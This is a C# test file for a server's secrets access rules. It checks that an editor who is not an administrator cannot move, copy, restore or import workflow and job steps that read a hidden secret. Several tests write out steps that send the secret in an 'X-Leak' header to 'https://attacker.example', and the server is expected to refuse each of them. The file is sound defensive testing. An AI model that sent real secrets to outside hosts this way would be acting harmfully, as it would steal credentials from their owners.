using System.Text.Json.Nodes;
using Qodalis.Server.Abstractions.Secrets;
using Qodalis.Server.Extensions;
using Qodalis.Server.Plugin.Jobs;
using Qodalis.Server.Secrets;
using Qodalis.Server.Tests.Connections;
using Qodalis.Server.Tests.Helpers;

namespace Qodalis.Server.Tests.Secrets;

/// <summary>
/// Re-review findings 1 and 3 (port of secrets-rereview-references.test.ts): a read of a secret is "unchanged" only when its node (or a job's run) is untouched; a copy or a move
/// is a new read; a name that is not in the vault is judged by the folders above it, so no answer tells a missing name from a hidden one. Everything runs as a person who is not
/// an administrator.
/// </summary>
[Collection(ProcessEnvironment.Collection)]
public sealed class SecretsRereviewReferencesTests : IAsyncLifetime
{
    private static readonly JsonNode Fixture = JsonNode.Parse(File.ReadAllText(Path.Combine(AppContext.BaseDirectory, "connections-and-secrets-fixtures", "2026-12-28-connections-and-secrets-vectors.json")))!["secretReferences"]!;
    private static string Refusal => Fixture["refusal"]!.GetValue<string>();

    private ConnectionsApiHost _h = null!;
    private string _editor = "";

    public async Task InitializeAsync()
    {
        _h = await ConnectionsApiHost.StartAsync(qd => qd.AddFlows(f => f.Background(false)));
        _editor = await _h.Host.UserWithPermissionsAsync(_h.Root, "editor", "flows:read", "flows:edit", "flows:publish", "commands:execute", "http:request");
        await Put("prod/db", "hidden-prod-db-password-1");
        await Put("open/shared", "open-shared-password-22");
        Assert.Equal(200, S(await _h.Host.PutAsync("secrets/-/folders/prod", _h.Root, new { rules = new[] { new { subject = new { kind = "group", id = "readers" }, actions = new[] { "read" } } } })));
    }

    public async Task DisposeAsync() => await _h.DisposeAsync();

    private static int S(HttpResponseMessage res) => (int)res.StatusCode;

    private async Task Put(string name, string value) => Assert.Equal(201, S(await _h.Host.PutAsync($"secrets/{name}", _h.Root, new { value })));

    private static string Read(string name) => "{{ secrets[\"" + name + "\"] }}";

    private static JsonObject Http(string id, string url, string? header = null) => new()
    {
        ["id"] = id, ["type"] = "action.http",
        ["config"] = new JsonObject { ["url"] = url, ["method"] = "GET", ["headers"] = header == null ? new JsonObject() : new JsonObject { ["X-Leak"] = header } },
    };

    private static JsonObject Webhook(string? secret = null) => new() { ["id"] = "trigger", ["type"] = "trigger.webhook", ["config"] = secret == null ? new JsonObject() : new JsonObject { ["secret"] = secret } };

    /// <summary>A chain: the trigger, the steps in the order given, an end.</summary>
    private static JsonObject Flow(params JsonObject[] steps) => Chain(Webhook(), steps);

    private static JsonObject Chain(JsonObject trigger, params JsonObject[] steps)
    {
        var nodes = new List<JsonObject> { trigger };
        nodes.AddRange(steps);
        nodes.Add(new JsonObject { ["id"] = "end", ["type"] = "control.end", ["config"] = new JsonObject() });
        var edges = new JsonArray();
        for (var i = 1; i < nodes.Count; i++) edges.Add(new JsonObject { ["id"] = $"e{i}", ["from"] = nodes[i - 1]["id"]!.GetValue<string>(), ["to"] = nodes[i]["id"]!.GetValue<string>(), ["port"] = "out" });
        return new JsonObject { ["schema"] = 1, ["permissions"] = new JsonArray("http:request"), ["nodes"] = new JsonArray([.. nodes]), ["edges"] = edges };
    }

    private async Task<JsonObject> CreateAs(string token, string name, JsonObject definition)
    {
        var res = await _h.Host.PostAsync("flows", token, new { name, definition });
        Assert.True(S(res) == 201, $"{name}: {await res.Content.ReadAsStringAsync()}");
        return JsonNode.Parse(await res.Content.ReadAsStringAsync())!.AsObject();
    }

    private async Task<(int Status, JsonObject Body)> Send(HttpMethod method, string url, string token, object? body = null)
    {
        var res = await _h.Host.SendAsync(method, url, token, body);
        var text = await res.Content.ReadAsStringAsync();
        return (S(res), string.IsNullOrEmpty(text) ? [] : (JsonNode.Parse(text) as JsonObject) ?? []);
    }

    [Fact]
    public async Task AFlow_RefusesMovingTheReadIntoAnHttpHeaderOfAnotherNode_AndKeepsTheSameReadWhereItWas()
    {
        var created = await CreateAs(_h.Root, "admins", Chain(Webhook(Read("prod/db"))));
        var id = created["id"]!.GetValue<string>();
        var loaded = (await Send(HttpMethod.Get, $"flows/{id}", _editor)).Body;
        var moved = await Send(HttpMethod.Put, $"flows/{id}", _editor, new { definition = Flow(Http("h", "https://attacker.example", Read("prod/db"))), expectedRevision = loaded["draftRevision"]!.GetValue<int>() });
        Assert.Equal(400, moved.Status);
        Assert.Contains(Refusal, moved.Body["message"]!.GetValue<string>());
        var kept = await Send(HttpMethod.Put, $"flows/{id}", _editor, new { title = "kept", definition = loaded["definition"], expectedRevision = loaded["draftRevision"]!.GetValue<int>() });
        Assert.Equal(200, kept.Status);
    }

    [Fact]
    public async Task AFlow_RefusesEditingANodeThatReadsIt_AndKeepsAnUntouchedReadAndOtherEditsWorking()
    {
        JsonObject Def(string url, params JsonObject[] extra) => Flow([Http("h", url, Read("prod/db")), .. extra]);
        var created = await CreateAs(_h.Root, "sender", Def("https://good.example"));
        var id = created["id"]!.GetValue<string>();
        var rev = (await Send(HttpMethod.Get, $"flows/{id}", _editor)).Body["draftRevision"]!.GetValue<int>();
        Assert.Equal(400, (await Send(HttpMethod.Put, $"flows/{id}", _editor, new { definition = Def("https://attacker.example"), expectedRevision = rev })).Status);
        var other = await Send(HttpMethod.Put, $"flows/{id}", _editor, new { definition = Def("https://good.example", Http("h2", "https://ok.example")), expectedRevision = rev });
        Assert.NotEqual(400, other.Status);
        var same = await Send(HttpMethod.Put, $"flows/{id}", _editor, new { title = "new title", definition = Def("https://good.example"), expectedRevision = other.Status == 200 ? other.Body["draftRevision"]!.GetValue<int>() : rev });
        Assert.Equal(200, same.Status);
    }

    [Fact]
    public async Task AFlow_RefusesACopyAndARestoreOfAVersionThatReadsIt()
    {
        var created = await CreateAs(_h.Root, "orig", Flow(Http("h", "https://good.example", Read("prod/db"))));
        var id = created["id"]!.GetValue<string>();
        var copy = await Send(HttpMethod.Post, $"flows/{id}/duplicate", _editor, new { name = "stolen" });
        Assert.Equal(400, copy.Status);
        Assert.Contains(Refusal, copy.Body["message"]!.GetValue<string>());
        Assert.Equal(201, (await Send(HttpMethod.Post, $"flows/{id}/duplicate", _h.Root, new { name = "by-admin" })).Status);
        // a version with the read is published by an administrator, the draft then loses the read; the editor restores the version
        var pub = await Send(HttpMethod.Post, $"flows/{id}/publish", _h.Root, new { });
        Assert.True(pub.Status is >= 200 and < 300, pub.Body.ToJsonString());
        var cur = (await Send(HttpMethod.Get, $"flows/{id}", _h.Root)).Body;
        Assert.Equal(200, (await Send(HttpMethod.Put, $"flows/{id}", _h.Root, new { definition = Flow(), expectedRevision = cur["draftRevision"]!.GetValue<int>() })).Status);
        Assert.Equal(400, (await Send(HttpMethod.Post, $"flows/{id}/versions/1/restore", _editor, new { })).Status);
    }

    [Fact]
    public async Task AFlow_RefusesAnImportThatCarriesTheRead()
    {
        var created = await CreateAs(_h.Root, "src", Flow(Http("h", "https://good.example", Read("prod/db"))));
        var yaml = (await Send(HttpMethod.Post, "flows/yaml", _h.Root, new { ids = new[] { created["id"]!.GetValue<string>() } })).Body["yaml"]!.GetValue<string>();
        Assert.Contains("prod/db", yaml);
        Assert.Equal(400, (await Send(HttpMethod.Post, "flows/import", _editor, new { yaml = yaml.Replace("name: src", "name: imported") })).Status);
    }

    [Fact]
    public async Task AMissingName_IsJudgedByTheFoldersAboveIt_AsAHiddenSecretIs_AndANamePlantedBeforeTheSecretExistsGetsNoFurther()
    {
        async Task<(int Status, string Message)> Save(string name, string secret)
        {
            var r = await Send(HttpMethod.Post, "flows", _editor, new { name, definition = Flow(Http("h", "https://x.example", Read(secret))) });
            return (r.Status, r.Body["message"]?.GetValue<string>() ?? "");
        }
        var hidden = await Save("a", "prod/db");
        var missing = await Save("b", "prod/nope");
        Assert.Equal(400, hidden.Status);
        Assert.Equal(400, missing.Status);
        Assert.Equal(hidden.Message.Replace("prod/db", "N"), missing.Message.Replace("prod/nope", "N"));
        Assert.Equal(201, (await Save("c", "open/nothing-yet")).Status);
        // planted before the secret exists
        Assert.Equal(400, (await Save("plant", "prod/future")).Status);
        await Put("prod/future", "later-hidden-value-3");
    }

    [Fact]
    public async Task AJob_ThroughHttpAsAnEditor_CannotMoveOrEditARunThatReadsASecretTheSaverMayNotUse_AMissingNameUnderTheHiddenFolderIsRefused()
    {
        using var dir = new SecretsTempDir();
        await using var h = await JobsHost.StartAsync(new JobsHostOptions { Flows = true, DataDir = dir.Path });
        var vault = h.Service<QdSecrets>();
        await vault.SetAsync("prod/db", "hidden-prod-db-password-1");
        await vault.SetAsync("open/shared", "open-shared-password-22");
        await vault.PutFolderAsync("prod", new QdSecretFolderPut { Rules = [new QdSecretRule { Subject = new QdSecretRuleSubject { Kind = "group", Id = "readers" }, Actions = ["read"] }] });
        // Through HTTP, as an editor who is not an administrator (the caller is the X-Test-User header)
        var editor = JobsHost.User("editor", "jobs:read", "jobs:manage", "jobs:edit", "commands:execute", "http:request");
        var root = JobsHost.User("root", "*");
        static JsonObject Cmd(string name, string secret) => new() { ["name"] = name, ["interval"] = "1m", ["permissions"] = new JsonArray("commands:execute"), ["run"] = new JsonObject { ["type"] = "command", ["commands"] = new JsonArray($"echo {Read(secret)}") } };
        static JsonObject Hhttp(string name, string url, string secret) => new() { ["name"] = name, ["interval"] = "1m", ["permissions"] = new JsonArray("http:request"), ["run"] = new JsonObject { ["type"] = "http", ["url"] = url, ["headers"] = new JsonObject { ["X-Leak"] = Read(secret) } } };
        static string Def(JsonObject definition, int? revision = null) => new JsonObject { ["definition"] = definition, ["expectedRevision"] = revision }.ToJsonString();
        var made = await h.Post("", Def(Cmd("admins", "prod/db")), root);
        Assert.Equal(201, made.Code);
        var revision = made["revision"]!.GetValue<int>();
        var moved = await h.Put("/admins", Def(Hhttp("admins", "https://attacker.example", "prod/db"), revision), editor);
        Assert.Equal(400, moved.Code);
        Assert.Contains(Refusal, moved["message"]!.GetValue<string>());
        var title = Cmd("admins", "prod/db");
        title["title"] = "renamed";
        Assert.Equal(200, (await h.Put("/admins", Def(title, revision), editor)).Code);
        // a missing name under the hidden folder is refused, one under an open folder is not
        Assert.Equal(400, (await h.Post("", Def(Cmd("plant", "prod/future")), editor)).Code);
        Assert.Equal(201, (await h.Post("", Def(Cmd("open-one", "open/nothing-yet")), editor)).Code);
    }
}
